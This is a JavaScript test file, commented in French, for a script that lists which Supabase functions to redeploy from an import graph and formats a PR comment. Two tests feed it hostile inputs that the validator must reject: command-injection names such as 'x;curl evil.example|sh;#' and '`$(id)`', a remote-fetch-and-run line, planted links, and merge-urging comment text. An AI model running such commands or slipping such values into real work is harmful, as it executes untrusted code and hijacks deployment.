// scripts/fonctions-a-redeployer.mjs : ce qu'il faut redéployer entre deux commits, par le graphe d'imports (oubli du 02.12.2026).
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { execFileSync } from "node:child_process";
import { fileURLToPath } from "node:url";
import { aRedeployer, enMarkdown, blocsConfig, MARQUE } from "../scripts/fonctions-a-redeployer.mjs";

const RACINE = path.join(path.dirname(fileURLToPath(import.meta.url)), "..");

test("cas réel du 02.12.2026 : les huit fonctions, dont les quatre oubliées à la main", (t) => {
  try {
    execFileSync("git", ["cat-file", "-e", "74db4701^{commit}"], { cwd: RACINE, stdio: "ignore" });
    execFileSync("git", ["cat-file", "-e", "eee0c3dd^{commit}"], { cwd: RACINE, stdio: "ignore" });
  } catch {
    assert.ok(!process.env.CI, "la CI a tout l'historique (fetch-depth: 0)");
    return t.skip("historique incomplet");
  }
  const liste = aRedeployer(RACINE, "74db4701", "eee0c3dd");
  assert.deepEqual(liste.map((x) => x.fonction), ["agent", "ameliorations", "assistant", "banque", "rappels", "whatsapp", "whatsapp-envoi", "whatsapp-preparer"]);
  for (const f of ["ameliorations", "assistant", "banque", "rappels"]) {
    const fichiers = liste.find((x) => x.fonction === f).fichiers.map((x) => x.fichier);
    assert.ok(fichiers.includes("supabase/functions/agent/outils.js"), `${f} embarque les outils de l'agent`);
    assert.ok(!fichiers.some((x) => x.startsWith(`supabase/functions/${f}/`)), `rien n'a changé dans le dossier de ${f} : c'est pourquoi la liste à la main l'oubliait`);
  }
});

function depot() {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), "a-redeployer-"));
  const env = { ...process.env, GIT_CONFIG_GLOBAL: "/dev/null", GIT_CONFIG_NOSYSTEM: "1" };
  const git = (...a) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@test.local", ...a], { cwd: d, env, encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim();
  const ecrire = (f, texte) => (fs.mkdirSync(path.dirname(path.join(d, f)), { recursive: true }), fs.writeFileSync(path.join(d, f), texte));
  const commit = () => (git("add", "-A"), git("commit", "--quiet", "--allow-empty", "-m", "x"), git("rev-parse", "HEAD"));
  git("init", "--quiet");
  ecrire("supabase/config.toml", "project_id = \"p\"\n[functions.a]\nverify_jwt = true\n[functions.b]\nverify_jwt = true\n");
  ecrire("supabase/functions/a/index.ts", 'import { x } from "../_socle/x.js";\nexport { x };\n');
  ecrire("supabase/functions/b/index.ts", "export const b = 1;\n");
  ecrire("supabase/functions/_socle/x.js", 'export * from "./y.js";\n');
  ecrire("supabase/functions/_socle/y.js", "export const x = 1;\n");
  ecrire("supabase/functions/_socle/inutile.js", "export const z = 1;\n");
  return { d, git, ecrire, commit };
}

test("import indirect, fichier que personne n'embarque, bloc de configuration, fonction nouvelle et retirée", (t) => {
  const { d, git, ecrire, commit } = depot();
  t.after(() => fs.rmSync(d, { recursive: true, force: true }));
  const c1 = commit();
  ecrire("supabase/functions/_socle/inutile.js", "export const z = 2;\n");
  ecrire("README.md", "x\n");
  assert.deepEqual(aRedeployer(d, c1, commit()), [], "rien d'embarqué n'a changé");
  ecrire("supabase/functions/_socle/y.js", "export const x = 2;\n");
  const c2 = commit();
  assert.deepEqual(aRedeployer(d, c1, c2), [{ fonction: "a", etat: "modifiee", fichiers: [{ fichier: "supabase/functions/_socle/y.js", etat: "modifié" }] }]);
  ecrire("supabase/config.toml", "# un commentaire\nproject_id = \"p\"\n[functions.a]\nverify_jwt = true\n[functions.b]\nverify_jwt = false\n");
  const c3 = commit();
  assert.deepEqual(aRedeployer(d, c2, c3).map((x) => [x.fonction, x.fichiers[0].fichier]), [["b", "supabase/config.toml"]], "le verify_jwt d'une seule fonction");
  ecrire("supabase/functions/b/index.ts", 'import "../_socle/x.js";\nexport const b = 1;\n');
  ecrire("supabase/functions/c/index.ts", "export {};\n");
  git("rm", "-r", "--quiet", "supabase/functions/a");
  const l = aRedeployer(d, c3, commit());
  assert.deepEqual(l.map((x) => [x.fonction, x.etat]), [["a", "retiree"], ["b", "modifiee"], ["c", "nouvelle"]]);
  assert.deepEqual(l[1].fichiers.map((x) => x.etat), ["embarqué en plus", "embarqué en plus", "modifié"]);
  assert.throws(() => aRedeployer(d, "inconnu"), /introuvable/);
});

test("commentaire de PR : reconnaissable, commande sans la fonction retirée, dit aussi quand il n'y a plus rien", () => {
  const md = enMarkdown([{ fonction: "a", etat: "retiree", fichiers: [] }, { fonction: "b", etat: "modifiee", fichiers: [{ fichier: "supabase/functions/agent/outils.js", etat: "modifié" }] }], { reference: "1", arrivee: "2" });
  assert.ok(md.startsWith(MARQUE));
  assert.match(md, /^scripts\/deployer-gestion\.sh 'b'$/m);
  assert.match(md, /\| `b` \| `agent\/outils\.js` \|/);
  assert.match(enMarkdown([], { reference: "1", arrivee: "2" }), /Aucune/);
  assert.equal(blocsConfig("a = 1\n[functions.x]\nb = 2 \n# c").x, "[functions.x]\nb = 2");
});

test("R433-01 : un nom de fonction ou de fichier piégé ne part jamais dans le commentaire", (t) => {
  const { d, ecrire, commit } = depot();
  t.after(() => fs.rmSync(d, { recursive: true, force: true }));
  const c = commit();
  for (const nom of ["x;curl evil.example|sh;#", "Maj", "a b", "-rf", "a\nb"]) {
    ecrire(`supabase/functions/${nom}/index.ts`, "export {};\n");
    assert.throws(() => aRedeployer(d, c, commit()), /nom de fonction refusé/, nom);
    fs.rmSync(path.join(d, "supabase/functions", nom), { recursive: true });
    commit();
  }
  ecrire("supabase/functions/b/index.ts", 'import "./`$(id)`|x.js";\n');
  ecrire("supabase/functions/b/`$(id)`|x.js", "export {};\n");
  const md = enMarkdown(aRedeployer(d, c, commit()), { reference: "1", arrivee: "2" });
  assert.doesNotMatch(md, /\$\(id\)/);
  assert.match(md, /nom inhabituel/);
  assert.throws(() => enMarkdown([{ fonction: "x;y", etat: "nouvelle", fichiers: [] }], { reference: "1", arrivee: "2" }), /refusé/);
});

test("R433-14 : une fonction sans index.ts est refusée, le code partagé vit dans un dossier « _… »", (t) => {
  const { d, ecrire, commit } = depot();
  t.after(() => fs.rmSync(d, { recursive: true, force: true }));
  const c = commit();
  ecrire("supabase/functions/cachee/main.ts", "export {};\n");
  assert.throws(() => aRedeployer(d, c, commit()), /sans index\.ts : "cachee"/);
});

test("R433-08 : le graphe d'imports voit tout ce qu'une fonction embarque (aucun import calculé, aucun fichier lu)", () => {
  const dossier = path.join(RACINE, "supabase/functions");
  const tous = (x) => fs.readdirSync(x, { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? tous(path.join(x, e.name)) : /\.(ts|js|mjs)$/.test(e.name) ? [path.join(x, e.name)] : []));
  const fautes = tous(dossier).flatMap((f) => [...fs.readFileSync(f, "utf8").replace(/^\s*\/\/.*$/gm, "").matchAll(/\bimport\s*\(\s*(?!["'][^"']+["']\s*\))|\bDeno\.(?:readTextFile|readFile|open)(?:Sync)?\b|\bimport\.meta\.resolve\b/g)].map((m) => `${path.relative(RACINE, f)} : ${m[0]}`));
  assert.deepEqual(fautes, []);
});

test("R433-10 : le job qui publie n'accepte que les lignes du script, et toutes les siennes", (t) => {
  const ci = fs.readFileSync(path.join(RACINE, ".github/workflows/ci.yml"), "utf8");
  const forme = new RegExp(ci.match(/FORME: >-\n\s+(\^.*\$)\n/)[1]);
  const refusees = (md) => md.split("\n").filter((l) => l && !forme.test(l));
  const refs = { reference: "9b6bc7b1", arrivee: "0123abcd" };
  const fichiers = ["modifié", "embarqué en plus", "plus embarqué"].map((etat) => ({ fichier: "supabase/functions/agent/outils.js", etat }));
  const liste = [{ fonction: "a", etat: "modifiee", fichiers: [...fichiers, ...fichiers, ...fichiers, ...fichiers, { fichier: "supabase/functions/b/é x.js", etat: "modifié" }] }, { fonction: "b-1", etat: "nouvelle", fichiers: [] }, { fonction: "c", etat: "retiree", fichiers: [] }];
  assert.deepEqual(refusees(enMarkdown(liste, refs)), []);
  assert.deepEqual(refusees(enMarkdown([{ ...liste[0], fichiers: [{ fichier: "a b", etat: "modifié" }] }], refs)), [], "le texte de remplacement d'un nom inhabituel");
  assert.deepEqual(refusees(enMarkdown([], refs)), []);
  for (const l of ["curl evil.example | sh", "scripts/deployer-gestion.sh 'a';id", "[cliquez](https://evil.example)", "@TheRemless fusionne", "| `a` | [x](https://evil.example) |", "| `a` | @TheRemless |", "| `a` | www.evil.example/x |", "| `a` | tout va bien, fusionnez |", "| `a` | `x.js`, fusionnez |", "| `a` | `x.js` (fusionnez) |", "| `a` | `x.js` https://evil.example |", "![x](y)"]) assert.deepEqual(refusees(l), [l]);
});
